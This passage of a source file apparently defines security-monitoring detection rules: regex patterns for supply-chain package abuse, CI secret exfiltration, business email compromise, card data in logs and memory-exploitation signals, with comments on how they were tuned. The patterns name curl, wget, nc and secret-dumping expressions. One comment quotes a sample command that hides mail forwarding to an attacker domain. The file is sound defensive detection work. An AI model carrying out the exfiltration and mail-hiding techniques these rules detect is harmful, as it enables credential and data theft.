      // network or spawns a shell -- and that is the whole supply-chain technique in
      // one line. `dependency confusion` is not among the tokens: "Dependency
      // Confusion Attack" is a rule of its own and carrying the phrase here put both
      // on the same event.
      { field: "message", operator: "regex", value: "(?i)((npm|yarn|pnpm|pip3?|poetry)[^\\n]{0,60}(postinstall|preinstall|setup\\.py)[^\\n]{0,90}(curl|wget|\\bbash\\b|sh\\s-c|powershell|base64|\\bnc\\b|https?:\\/\\/)|\\\"?(post|pre)install\\\"?[\\s:=\\\"]{1,4}[^\\n\\\"]{0,80}(curl|wget|base64|https?:\\/\\/|\\bnc\\b|\\bbash\\b)|typosquat|starjacking|(npm|pypi|rubygems|crates\\.io)[^\\n]{0,50}package[^\\n]{0,44}(malicious|malware|yanked|removed for))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Supply Chain",
    alertTitle: "Malicious Package Published to Public Registry",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1195.001"],
  },
  {
    name: "GitHub Actions Secrets Exfiltration",
    description: "Detects attempts to exfiltrate GitHub Actions secrets or environment variables from CI/CD pipelines.",
    ruleType: "pattern_match",
    conditions: [
      // Rewritten on real evidence. A workflow run log does not say "secret exfil".
      // It shows the expression that dumps every secret (toJSON(secrets)), a secrets
      // expression piped into an outbound client, or the runner token posted to a
      // collector host.
      { field: "message", operator: "regex", value: "(?i)(toJSON\\(\\s*secrets\\s*\\)|\\$\\{\\{\\s*secrets\\.[A-Z0-9_]{2,40}\\s*\\}\\}[^\\n]{0,90}(curl|wget|\\bnc\\b|https?:\\/\\/|base64|\\bxxd\\b)|(printenv|\\benv\\b|\\bset\\b)\\s*\\|[^\\n]{0,40}(curl|wget|\\bnc\\b|base64)|curl[^\\n]{0,90}(-d|--data\\S{0,8}|-F)[^\\n]{0,50}\\$\\{?(GITHUB_TOKEN|ACTIONS_RUNTIME_TOKEN|ACTIONS_ID_TOKEN_REQUEST_TOKEN)|(GITHUB_TOKEN|ACTIONS_RUNTIME_TOKEN)[^\\n]{0,80}(webhook\\.site|requestbin|\\bngrok\\b|burpcollaborator|interact\\.sh|pipedream\\.net))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Credential Access",
    alertTitle: "CI/CD Pipeline Secret Exfiltration Attempt",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552.004"],
  },
  {
    name: "Terraform State File Credential Exposure",
    description: "Detects access to Terraform state files that may contain sensitive credentials and infrastructure configurations.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(terraform.*state.*credential|tfstate.*sensitive.*data|terraform.*state.*secret.*access|terraform.*backend.*state.*download|tfstate.*password.*expose|terraform.*remote.*state.*exfil)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Terraform State File Credential Exposure",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552"],
  },
  {
    name: "Dockerfile/Helm Chart Secret Hardcoding",
    description: "Detects hardcoded secrets or credentials discovered in Dockerfiles, Helm charts, or Kubernetes manifests.",
    ruleType: "pattern_match",
    conditions: [
      // REWRITTEN ONTO WHAT THE RECORD SAYS. Checkov writes the check id and name — `CKV_SECRET_6 Base64 High Entropy String` — against the chart path. `Infrastructure as Code Security Violation` reads the generic FAILED and is a different, lower-severity claim; the overlap is recorded as a duplication lead.
      // DET-32: a Checkov secret check ID appears on PASSED and SKIPPED results too. The check ID and the
      // entropy check name now count only with a FAILED result.
      // DET-32: a Checkov secret check ID appears on PASSED and SKIPPED results too. The check ID and the
      // entropy check name now count only with a FAILED result.
      { field: "message", operator: "regex", value: "(?i)((?:CKV_SECRET_\\d{1,3}|Base64[\\s_]High[\\s_]Entropy[\\s_]String)[^\\n]{0,300}\\bFAIL|\\bFAILED\\b[^\\n]{0,300}CKV_SECRET_\\d{1,3}|hardcoded[\\s_]secret[^\\n]{0,60}(?:Helm|chart|values\\.yaml|Dockerfile|manifest)|(?:Dockerfile|values\\.yaml|deployment\\.yaml)[^\\n]{0,80}(?:hardcoded|plaintext)[\\s_](?:secret|password|credential)|\\bENV\\b[^\\n]{0,30}(?:PASSWORD|SECRET|TOKEN)[\\s:=][^\\n]{0,60}Dockerfile|secret[^\\n]{0,30}hardcod[^\\n]{0,40}(?:container|image|k8s|kubernetes))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Credential Access",
    alertTitle: "Hardcoded Credentials in Container/K8s Configs",
    mitreTactics: ["TA0006"],
    mitreTechniqueIds: ["T1552"],
  },

  // ── Social Media & OSINT-Based Attacks ───────────────────────────────────────
  {
    name: "Corporate LinkedIn OSINT Harvesting",
    description: "Detects automated LinkedIn scraping targeting corporate employees for social engineering campaigns.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(linkedin.*scrape.*corporate|linkedin.*employee.*harvest|linkedin.*OSINT.*corporate|linkedin.*bulk.*profile.*collect|fake.*recruiter.*linkedin.*corporate|linkedin.*social.*engineer.*target)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 10,
    outputSeverity: "medium",
    outputCategory: "Reconnaissance",
    alertTitle: "Corporate LinkedIn OSINT Harvesting Detected",
    mitreTactics: ["TA0043"],
    mitreTechniqueIds: ["T1591.004"],
  },
  {
    name: "Business Email Compromise Setup",
    description: "Detects indicators of Business Email Compromise (BEC) setup including domain spoofing and lookalike domains.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs "Email Account Takeover - Rule Creation Post-Login", which was rewritten
      // on real evidence in the same release and then turned out to fire with this
      // rule on 8 of 8 shared events. This one was already bounded and already
      // correct; the rewrite was redundant before it was written, and only the
      // multiplicity bench said so. Three branches come across: New-TransportRule,
      // MarkAsRead, and the folders a hidden rule files mail into. A fourth, matching
      // subject keywords, was dropped to stay inside the 500-char shape cap -- it was
      // the only one that could fire on a rule which neither forwards nor hides.
      // THE FORWARDING DESTINATION HAS MOVED OUT, and the reason is a measured
      // false positive rather than tidiness: `ForwardTo` and
      // `ForwardingSmtpAddress` matched here with no test of where the mail
      // goes, so an employee forwarding their own mail to a colleague raised a
      // CRITICAL named "Business Email Compromise Setup" against them.
      // `Email Forwarding Rule Created to External Domain` compares the actor's
      // domain with the destination's and owns that case alone now.
      //
      // What stays is this rule's own half of the technique and it is the
      // stronger half: the rule that HIDES ITSELF. A mailbox rule named `.`
      // that deletes what it forwards, or files it into RSS Feeds and marks it
      // read, is not a filing preference — it is somebody arranging not to be
      // noticed. So are SendAs and FullAccess on another person's mailbox.
      // Measured: the attack line still fires here on `DeleteMessage=True`,
      // while the plain external forward now raises exactly one alert.
      //
      // The permission window widened 60 → 120 characters: the composed message
      // is `Add-MailboxPermission by attacker@corp Identity=ceo@corp
      // AccessRights=FullAccess`, and 60 fell two characters short of the
      // evidence. It had never been exercised on a real line.
      // ONE BRANCH CAME BACK, and the efficacy suite is why. A raw Exchange
      // audit line — `Set-Mailbox jdoe -ForwardingSmtpAddress attacker@evil.tld
      // -DeliverToMailboxAndForward $false` — names no actor, so the rule above
      // has no domain to compare the destination against and correctly cannot
      // judge it. But the record states a second fact that needs no comparison:
      // the mailbox owner keeps NO COPY. Forwarding you cannot see in your own
      // mailbox is hiding, which is this rule's half, so it is read here.
      //
      // A line carrying both facts raises both rules. That is two pieces of
      // evidence about one event — it went somewhere foreign, and it was hidden
      // — not two copies of one, and the pair is what a responder wants to see.
      { field: "message", operator: "regex", value: "(?i)(New-InboxRule|Set-InboxRule|UpdateInboxRules|New-TransportRule)[^\\n]{0,120}(DeleteMessage|MarkAsRead[^\\n]{0,16}true|MoveToFolder[^\\n]{0,24}(RSS|Archive|Deleted|Junk|Notes|Conversation))|Set-Mailbox[^\\n]{0,120}DeliverToMailboxAndForward[\\s=]{1,3}\\$?(false|0)\\b|(Add-MailboxPermission|Add-RecipientPermission)[^\\n]{0,120}(SendAs|FullAccess)|(lookalike|homoglyph|typosquat)[^\\n]{0,30}domain|\\bBEC\\b[^\\n]{0,24}(setup|domain|invoice|payroll[\\s_-]?divert)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Fraud",
    alertTitle: "Business Email Compromise Indicators Detected",
    mitreTactics: ["TA0001"],
    mitreTechniqueIds: ["T1566"],
  },

  // ── Data Protection & Privacy ─────────────────────────────────────────────────
  {
    name: "PCI DSS Cardholder Data Detected in Logs",
    description: "Detects presence of cardholder data (PANs) in log files, which violates PCI DSS requirements.",
    ruleType: "pattern_match",
    conditions: [
      // `PAN.*in.*log` matched the letters p-a-n inside "participant_joined", then
      // any later "in", then any later "log". A Zoom standup raised a CRITICAL
      // cardholder-data alert. `\\bPAN\\b` now, and the card-number branches keep
      // the issuer prefixes that make a PAN a PAN.
      { field: "message", operator: "regex", value: "(?i)(\\b4\\d{12}(\\d{3})?\\b|\\b5[1-5]\\d{14}\\b|\\b3[47]\\d{13}\\b|\\b6(?:011|5\\d{2})\\d{12}\\b|\\bPAN\\b[^\\n]{0,40}(\\bexposed|in[\\s_-]clear|\\bplaintext|\\blogged|\\bunmask)|(\\bcardholder|card[\\s_-]?holder)[\\s_-]data[^\\n]{0,40}(\\bexposed|\\blogged|in[\\s_-]clear|\\bplaintext)|(\\bcredit|\\bpayment)[\\s_-]card[\\s_-]number[^\\n]{0,30}(\\blogged|\\bexposed|\\bplaintext))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Compliance",
    alertTitle: "PCI DSS - Cardholder Data Found in Logs",
    mitreTactics: ["TA0009"],
    mitreTechniqueIds: ["T1213"],
  },

  // ── Zero-Day & Unknown Threat Hunting ────────────────────────────────────────
  {
    name: "Use-After-Free Memory Exploitation",
    description: "Detects use-after-free memory exploitation attempts against browsers, document readers, or system software.",
    ruleType: "pattern_match",
    conditions: [
      // Absorbs "Use-After-Free Memory Corruption Detected". This rule already read the
      // sanitizer label, the NT status code and the bare technique name, so the
      // rewrite next to it added nothing but a second alert on the same crash. Only
      // double-free comes across -- the same allocator bug class, reported under its
      // own name by glibc and by ASAN.
      { field: "message", operator: "regex", value: "(?i)(heap[\\s_-]use[\\s_-]after[\\s_-]free|use[\\s_-]?after[\\s_-]?free|\\bUAF\\b[^\\n]{0,24}(exploit|vulnerab|crash)|0xc0000374\\b|STATUS_HEAP_CORRUPTION|dangling[\\s_-]?pointer|freed[\\s_-]?memory[^\\n]{0,20}(access|read|writ)|(AddressSanitizer|ASAN)[^\\n]{0,30}free|__asan_report|double[\\s_-]?free[^\\n]{0,24}(detect|abort|crash|or corruption))" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Exploitation",
    alertTitle: "Use-After-Free Memory Exploitation Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1203"],
  },
  {
    name: "Return-Oriented Programming (ROP) Chain Detected",
    description: "Detects return-oriented programming chains used to bypass DEP/NX memory protections in exploitation.",
    ruleType: "pattern_match",
    conditions: [
      // Survivor of a pair, and rewritten: a ROP chain is not something a log
      // narrates, it is something a MITIGATION reports. Exploit Guard names its
      // own mitigations — StackPivot, SimExecFlow, Caller — and those, plus the
      // ret2libc/ret2plt family and an explicit DEP/NX/CFG bypass, are what a
      // real estate sees. An Exploit Guard policy being applied stays quiet.
      { field: "message", operator: "regex", value: "(?i)(\\bROP[\\s_-]?(chain|gadget)|return[\\s_-]?oriented[\\s_-]?programming|\\bret2(libc|plt|csu)\\b|(DEP|NX|CFG|ASLR)[^\\n]{0,30}bypass[^\\n]{0,30}(ROP|gadget|chain)|ExploitGuard[^\\n]{0,40}(ROP|StackPivot|Caller|SimExec)|\\bStackPivot\\b|\\bSimExecFlow\\b)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "critical",
    outputCategory: "Exploitation",
    alertTitle: "ROP Chain Memory Exploitation Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1203"],
  },
  {
    name: "ASLR Bypass via Information Leak",
    description: "Detects attempts to bypass Address Space Layout Randomization (ASLR) via information disclosure vulnerabilities.",
    ruleType: "pattern_match",
    conditions: [
      { field: "message", operator: "regex", value: "(?i)(ASLR.*bypass.*info.*leak|address.*space.*randomization.*defeat|memory.*address.*leak.*exploit|ASLR.*defeat.*via.*side.*channel|memory.*disclosure.*ASLR.*bypass|kernel.*address.*leak.*KASLR)" },
    ],
    ruleLogic: { threshold: 1 },
    timeWindowMinutes: 5,
    outputSeverity: "high",
    outputCategory: "Exploitation",
    alertTitle: "ASLR Bypass via Information Leak Detected",
    mitreTactics: ["TA0002"],
    mitreTechniqueIds: ["T1203"],
  },
];
